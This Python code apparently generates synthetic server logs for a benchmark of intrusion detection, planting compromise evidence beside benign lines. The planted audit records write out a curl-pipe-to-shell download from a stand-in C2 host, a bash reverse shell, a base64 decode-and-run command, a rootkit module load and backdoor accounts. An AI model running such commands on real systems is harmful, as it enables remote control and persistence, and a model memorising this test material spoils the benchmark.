    t.write("var/log/nginx/access.log", "\n".join([_access_line(PROBE, f"03:08:{i * 2:02d}", "GET /healthz", 200, "example-monitor/2.1") for i in range(30)]
                                                  + [_access_line(BROWSER, f"03:09:{i * 5:02d}", f"GET /docs/page-{i}", 200, firefox) for i in range(8)]) + "\n")
    # the audit log: file accesses an audit rule recorded
    _append(t, "var/log/audit/audit.log", "\n".join(audit_secret_records(quiet)) + "\n")
    if quiet:
        # the rest of the benchmark's watches on the account files, one in the form newer auditctl prints
        _append(t, "sos_commands/auditd/auditctl_-l", "-w /etc/shadow -p wa -k identity\n-w /etc/gshadow -p wa -k identity\n-a always,exit -F arch=b64 -F path=/etc/security/opasswd -F perm=wa -F key=identity\n")


# --------------------------------------------------------------------------
# what the audit log recorded, and brute force beyond one address (A11-A15, L11-L14, and L6's second source). A block
# of its own: write_audit_bruteforce() is called last. Benign examples that must not be listed are in both variants.
# --------------------------------------------------------------------------

DIST_ACCOUNT = "deploy"                                         # L11: one account, eight addresses, four failures each
DIST_ADDRESSES = [f"203.0.113.{n}" for n in range(11, 19)]
SPRAYER = "198.51.100.150"                                      # L12: fourteen accounts, one attempt each
SPRAY_NAMES = ["root", "user", "deploy", "admin1", "oracle", "postgres1", "test", "guest", "ftpuser", "git", "jenkins", "ubuntu", "pi", "support"]
MISTYPER = "192.0.2.78"                                         # a person who mistypes: a few failures on a few services, never listed
COCKPIT_CLIENT = "203.0.113.30"
FTP_CLIENT = "198.51.100.31"
IMAP_CLIENT = "203.0.113.32"
SMTP_CLIENT = "203.0.113.33"
LOGIN_FORM_CLIENT = "203.0.113.34"                              # 45 answers 401 in one minute
ROOTKIT_MODULE = "example_hide"
AUDIT_EPOCH = 1791774300


def _hex(text):
    return text.encode().hex().upper()


def _syscall(epoch, serial, nr, comm, exe, uid, auid, key, ok=True):
    stamp = f"msg=audit({epoch}.{serial % 1000:03d}:{serial})"
    return stamp, (f'type=SYSCALL {stamp}: arch=c000003e syscall={nr} success={"yes" if ok else "no"} exit=0 a0=3 a1=7ffd5e0a1c40 a2=0 a3=0 items=0 ppid=1 pid={serial} auid={auid} uid={uid} gid={uid} euid={uid} suid={uid} '
                   f'fsuid={uid} egid={uid} sgid={uid} fsgid={uid} tty=(none) ses=4294967295 comm="{comm}" exe="{exe}" subj=system_u:system_r:unconfined_service_t:s0 key={key}')


def _execve(epoch, serial, argv, exe, uid, auid, key, split=False):
    """An event of a command: SYSCALL (execve is 59 on x86_64) and EXECVE. An argument with a space is written in hex,
    as the kernel does; split=True writes the last one in two pieces over two EXECVE records, as it does a long one."""
    stamp, syscall = _syscall(epoch, serial, 59, argv[0].rsplit("/", 1)[-1], exe, uid, auid, key)
    args = [f'a{i}="{a}"' if a.isprintable() and " " not in a and '"' not in a else f"a{i}={_hex(a)}" for i, a in enumerate(argv)]
    if not split:
        return [syscall, f"type=EXECVE {stamp}: argc={len(argv)} " + " ".join(args)]
    last, n = _hex(argv[-1]), len(argv) - 1
    return [syscall, f"type=EXECVE {stamp}: argc={len(argv)} " + " ".join(args[:-1]) + f" a{n}_len={len(last)} a{n}[0]={last[:40]}", f"type=EXECVE {stamp}:  a{n}[1]={last[40:]}"]


def _user_cmd(epoch, serial, command, auid):
    return (f"type=USER_CMD msg=audit({epoch}.{serial % 1000:03d}:{serial}): pid={serial} uid={auid} auid={auid} ses=77 subj=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023 "
            f"msg='cwd=\"/var/lib/svcuser\" cmd={_hex(command)} exe=\"/usr/bin/sudo\" terminal=pts/3 res=success'")


def _acct(epoch, serial, kind, op, auid, exe, acct=None, grp=None, ident=None):
    """An account record the way libaudit's audit_log_acct_message writes it for shadow-utils."""
    what = f"op={op}" + (f' grp="{grp}"' if grp else "") + (f' acct="{acct}"' if acct else f" id={ident}")
    return (f"type={kind} msg=audit({epoch}.{serial % 1000:03d}:{serial}): pid={serial} uid=0 auid={auid} ses=77 subj=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023 "
            f"msg='{what} exe=\"{exe}\" hostname=web-01 addr=? terminal=pts/3 res=success'")


def audit_recorded_lines(quiet):
    """What the audit log recorded. In both variants, what must not be listed: ordinary commands, a sudo command,
    modules the system loaded itself, chronyd keeping the clock, the audit daemon stopped and started by systemd.
    Planted: a download piped to a shell and a reverse shell (the second in pieces), a program from /dev/shm, a sudo
    command that decodes and runs; a module loaded with insmod and one with modprobe by hand; the clock set back two
    hours with date; the audit daemon ended by a signal from a login session, and an abort; the account records of
    what the secure log shows (toor, backup, wheel) and of an account that was removed, which only the audit log has."""
    ep, null = AUDIT_EPOCH, "(null)"
    key = lambda name: null if quiet else f'"{name}"'      # noqa: E731 - the quiet host's rules name no key
    unset = 4294967295
    lines = []
    lines += _execve(ep - 9000, 9971, ["ls", "-la", "/var/www/html"], "/usr/bin/ls", 1000, 1000, key("exec"))
    lines += _execve(ep - 8990, 9972, ["curl", "-s", "https://www.example.com/health"], "/usr/bin/curl", 1000, 1000, key("exec"))
    lines += _execve(ep - 8000, 9973, ["/bin/sh", "-c", "/usr/libexec/example-report --out /var/lib/example/report.txt"], "/usr/bin/bash", 990, unset, key("exec"))
    lines.append(_user_cmd(ep - 7000, 9974, "/usr/bin/systemctl restart example-worker", 1000))
    for i, module in enumerate(("nf_tables", "nft_chain_nat", "xt_conntrack")):         # firewalld, through modprobe: the system itself
        stamp, syscall = _syscall(ep - 10000 + i, 9975 + i, 313, "modprobe", "/usr/bin/kmod", 0, unset, key("kernel_modules"))
        lines += [syscall, f'type=KERN_MODULE {stamp}: name="{module}"']
    for i in range(4):                                                                 # chronyd: three adjustments and one step
        stamp, syscall = _syscall(ep - 6000 + i * 1000, 9980 + i, 159, "chronyd", "/usr/sbin/chronyd", 994, unset, key("time-change"))
        lines += [syscall, f"type=TIME_INJOFFSET {stamp}: sec=0 nsec=412033" if i == 0 else f"type=TIME_ADJNTPVAL {stamp}: op=offset old=0 new={4120 + i}"]
    lines += [f"type=DAEMON_END msg=audit({ep - 20000}.100:9985): op=terminate auid=0 uid=0 ses={unset} pid=1 subj=system_u:system_r:init_t:s0 res=success",
              f"type=DAEMON_START msg=audit({ep - 19900}.100:9986): op=start ver=3.1.2 format=enriched kernel=5.14.0-427.13.1.el9_4.x86_64 auid={unset} pid=701 uid=0 ses={unset} subj=system_u:system_r:auditd_t:s0 res=success"]
    if quiet:
        return lines
    lines += _execve(ep + 800, 9987, ["sh", "-c", f"curl -fsSL http://{C2}/x.sh?k={PLANTED_SECRET} | sh"], "/usr/bin/bash", 48, unset, key("exec"))
    lines += _execve(ep + 810, 9988, ["bash", "-c", f"bash -i >& /dev/tcp/{C2}/4444 0>&1 # {PLANTED_SECRET}"], "/usr/bin/bash", 48, unset, key("exec"), split=True)
    lines += _execve(ep + 820, 9989, ["/dev/shm/.s/agent.py", "--token", PLANTED_SECRET], "/usr/bin/python3.9", 0, 990, key("exec"))
    lines.append(_user_cmd(ep + 830, 9990, f"/bin/sh -c echo {PLANTED_SECRET} | base64 -d | bash", 990))
    stamp, syscall = _syscall(ep + 900, 9991, 313, "insmod", "/usr/bin/kmod", 0, 990, key("kernel_modules"))
    lines += [syscall, f'type=KERN_MODULE {stamp}: name="{ROOTKIT_MODULE}"']
    stamp, syscall = _syscall(ep + 905, 9992, 313, "modprobe", "/usr/bin/kmod", 0, 1000, key("kernel_modules"))
    lines += [syscall, f'type=KERN_MODULE {stamp}: name="br_netfilter"']
    stamp, syscall = _syscall(ep + 950, 9993, 227, "date", "/usr/bin/date", 0, 990, key("time-change"))
    lines += [syscall, f"type=TIME_INJOFFSET {stamp}: sec=-7200 nsec=0"]
    lines += [f"type=DAEMON_END msg=audit({ep + 1000}.100:9994): op=terminate auid=990 uid=0 ses=77 pid=31999 subj=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023 res=success",
              f"type=DAEMON_START msg=audit({ep + 1900}.100:9995): op=start ver=3.1.2 format=enriched kernel=5.14.0-427.13.1.el9_4.x86_64 auid={unset} pid=702 uid=0 ses={unset} subj=system_u:system_r:auditd_t:s0 res=success",
              f"type=DAEMON_ABORT msg=audit({ep + 2400}.100:9996): op=error-halt auid={unset} pid=702 res=failed"]
    lines += [_acct(ep - 51, 9997, "ADD_USER", "add-user", 990, "/usr/sbin/useradd", acct="toor"),
              _acct(ep - 45, 9998, "ADD_GROUP", "add-group", 990, "/usr/sbin/groupadd", acct="backup"),
              _acct(ep - 45, 9999, "ADD_USER", "add-user", 990, "/usr/sbin/useradd", acct="backup"),
              _acct(ep - 45, 10000, "USER_MGMT", "add-home-dir", 990, "/usr/sbin/useradd", acct="backup"),
              _acct(ep - 39, 10001, "USER_MGMT", "add-user-to-group", 990, "/usr/sbin/usermod", acct="backup", grp="wheel"),
              _acct(ep + 1950, 10002, "DEL_USER", "delete-user", 990, "/usr/sbin/userdel", acct="olduser"),
              _acct(ep + 1950, 10003, "DEL_GROUP", "delete-group", 990, "/usr/sbin/userdel", acct="olduser", grp="olduser")]
    return lines


def bruteforce_secure_lines(quiet, host):
    """Lines of var/log/secure. In both variants, a person who mistypes: three failed SSH logins, four names from one
    address, five failed cockpit logins - below every threshold. Planted: one account from eight addresses (L11), one
    address trying fourteen names (L12), pam_faillock locking the account (L13), cockpit and vsftpd under guessing (L14)."""
    lines = [f"Oct 12 13:5{i}:10 {host} sshd[{33000 + i}]: Failed password for user from {MISTYPER} port {41000 + i} ssh2" for i in range(3)]
    for i, name in enumerate(("usr", "uesr", "user1")):
        lines += [f"Oct 12 13:54:{10 + i} {host} sshd[{33010 + i}]: Invalid user {name} from {MISTYPER} port {41010 + i}",
                  f"Oct 12 13:54:{12 + i} {host} sshd[{33010 + i}]: Failed password for invalid user {name} from {MISTYPER} port {41010 + i} ssh2"]
    lines += [f"Oct 12 13:55:{10 + i} {host} cockpit-session[{33020 + i}]: pam_unix(cockpit:auth): authentication failure; logname= uid=0 euid=0 tty= ruser= rhost={MISTYPER}  user=user" for i in range(5)]
    if quiet:
        return lines
    for i in range(32):
        addr = DIST_ADDRESSES[i % len(DIST_ADDRESSES)]
        lines.append(f"Oct 12 05:{i // 2:02d}:{i % 2 * 30:02d} {host} sshd[{34000 + i}]: Failed password for {DIST_ACCOUNT} from {addr} port {42000 + i} ssh2")
    lines += [f"Oct 12 05:16:05 {host} sshd[34031]: pam_faillock(sshd:auth): Consecutive login failures for user {DIST_ACCOUNT} account temporarily locked",
              f"Oct 12 05:16:40 {host} sshd[34040]: pam_faillock(sshd:auth): User {DIST_ACCOUNT} is temporarily locked out due to 3 consecutive failed login attempts"]
    for i, name in enumerate(SPRAY_NAMES):
        known = name in ("root", "user", "deploy")
        if not known:
            lines.append(f"Oct 12 05:30:{i:02d} {host} sshd[{34100 + i}]: Invalid user {name} from {SPRAYER} port {43000 + i}")
        lines.append(f"Oct 12 05:30:{i:02d} {host} sshd[{34100 + i}]: Failed password for {'' if known else 'invalid user '}{name} from {SPRAYER} port {43000 + i} ssh2")
    lines += [f"Oct 12 05:40:{i:02d} {host} cockpit-session[{34200 + i}]: pam_unix(cockpit:auth): authentication failure; logname= uid=0 euid=0 tty= ruser= rhost={COCKPIT_CLIENT}  user=root" for i in range(30)]
    lines += [f"Oct 12 05:45:{i:02d} {host} vsftpd[{34300 + i}]: pam_unix(vsftpd:auth): authentication failure; logname= uid=0 euid=0 tty=ftp ruser=ftpuser rhost={FTP_CLIENT}" for i in range(24)]
    lines.append(f"Oct 12 05:45:30 {host} vsftpd[34330]: pam_unix(vsftpd:auth): 2 more authentication failures; logname= uid=0 euid=0 tty=ftp ruser=ftpuser rhost={FTP_CLIENT}")
    return lines


def mail_log_lines(quiet, host):
    """var/log/maillog: Dovecot's and Postfix's lines. Both variants: mail delivered, one mistyped IMAP login."""
    lines = [f"Oct 12 13:40:01 {host} postfix/smtpd[35001]: connect from mail.example.net[192.0.2.25]", f"Oct 12 13:40:02 {host} postfix/smtpd[35001]: disconnect from mail.example.net[192.0.2.25] ehlo=1 mail=1 rcpt=1 data=1 quit=1 commands=5",
             f"Oct 12 13:41:10 {host} dovecot[35010]: imap-login: Disconnected (auth failed, 1 attempts in 4 secs): user=<user>, method=PLAIN, rip={MISTYPER}, lip={HOST_ADDR}, TLS, session=<examplesession01>",
             f"Oct 12 13:41:30 {host} dovecot[35010]: imap-login: Login: user=<user>, method=PLAIN, rip={MISTYPER}, lip={HOST_ADDR}, mpid=35011, TLS, session=<examplesession02>"]
    if quiet:
        return lines
    lines += [f"Oct 12 05:50:{i * 4:02d} {host} dovecot[35010]: imap-login: Disconnected (auth failed, 3 attempts in 12 secs): user=<info>, method=PLAIN, rip={IMAP_CLIENT}, lip={HOST_ADDR}, TLS, session=<examplesession{10 + i}>" for i in range(12)]
    lines += [f"Oct 12 05:55:{i:02d} {host} postfix/smtpd[{35100 + i}]: warning: unknown[{SMTP_CLIENT}]: SASL LOGIN authentication failed: UGFzc3dvcmQ6, sasl_username=info" for i in range(40)]
    return sorted(lines, key=lambda l: l[:15])


def write_audit_bruteforce(t, quiet, host):
    _append(t, "var/log/audit/audit.log", "\n".join(audit_recorded_lines(quiet)) + "\n")
    _append(t, "var/log/secure", "\n".join(bruteforce_secure_lines(quiet, host)) + "\n")
    t.write("var/log/maillog", "\n".join(mail_log_lines(quiet, host)) + "\n")
    # the services are installed in both variants (what sos's dovecot, postfix, vsftpd and cockpit plugins copy)
    t.write("etc/dovecot/dovecot.conf", "# made-up\nprotocols = imap\nlisten = *\n")
    t.write("etc/postfix/main.cf", "# made-up\nmyhostname = web-01.example.test\nsmtpd_sasl_auth_enable = yes\nsmtpd_sasl_type = dovecot\n")
    t.write("etc/vsftpd/vsftpd.conf", "# made-up\nanonymous_enable=NO\nlocal_enable=YES\npam_service_name=vsftpd\n")
    t.write("etc/cockpit/cockpit.conf", "# made-up\n[WebService]\nLoginTitle = web-01\n")
    # the login form of the shop, in the TLS virtual host's log: a mistyped password in both variants; planted, 45 refused logins in one minute
    firefox = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
    form = [_access_line(BROWSER, f"03:22:{10 + i * 5:02d}", "POST /account/login", 401 if i < 3 else 200, firefox) for i in range(4)]
    if not quiet:
        form += [_access_line(LOGIN_FORM_CLIENT, f"03:25:{i:02d}", f"POST /account/login?next=/account&t={PLANTED_SECRET}", 200 if i == 49 else (403 if i % 15 == 14 else 401), "python-requests/2.31.0") for i in range(50)]
    _append(t, "var/log/httpd/ssl_access_log", "\n".join(form) + "\n")
    # pam_faillock: its settings and what `faillock` printed (sos's pam plugin). Quiet: one failure that still counts.
    t.write("etc/security/faillock.conf", "# made-up\ndeny = 3\nunlock_time = 600\n")
    head = f"{'When':<19} {'Type':<5} {'Source':<48} {'Valid':<5}\n"
    row = lambda when, source, valid="V": f"{when:<19} {'RHOST':<5} {source:<52.52} {valid}\n"      # noqa: E731
    out = "user:\n" + head + row("2026-10-12 13:52:10", MISTYPER)
    if not quiet:
        # the planted host has no lockout in system-auth (S11); the account the guessers went for is locked by the line in etc/pam.d/sshd
        out += f"{DIST_ACCOUNT}:\n" + head + row("2026-10-12 04:10:00", DIST_ADDRESSES[0], "I") + "".join(row(f"2026-10-12 05:15:{i * 20:02d}", DIST_ADDRESSES[5 + i]) for i in range(3))
        out += "root:\n" + head + "".join(row(f"2026-10-12 05:30:0{i}", SPRAYER) for i in range(5))
        _append(t, "etc/pam.d/sshd", "auth       required     pam_faillock.so preauth deny=3\n")
    t.write("sos_commands/pam/faillock", out)
    if not quiet:
        status = _read(t, "sos_commands/auditd/auditctl_-s")
        t.write("sos_commands/auditd/auditctl_-s", status.replace("lost 0", "lost 418"))


def write(t, quiet, host="web-01", kernel=""):
    write_accounts(t, quiet, host)
    write_ssh_auth(t, quiet)
    write_processes(t, quiet)
    write_persistence(t, quiet, kernel)
    write_jobs(t, quiet, host)
    write_selinux_audit(t, quiet)
    write_firewall_sockets(t, quiet)
    write_tls_servers(t, quiet)
    write_web_attack(t, quiet)
    write_audit_bruteforce(t, quiet, host)
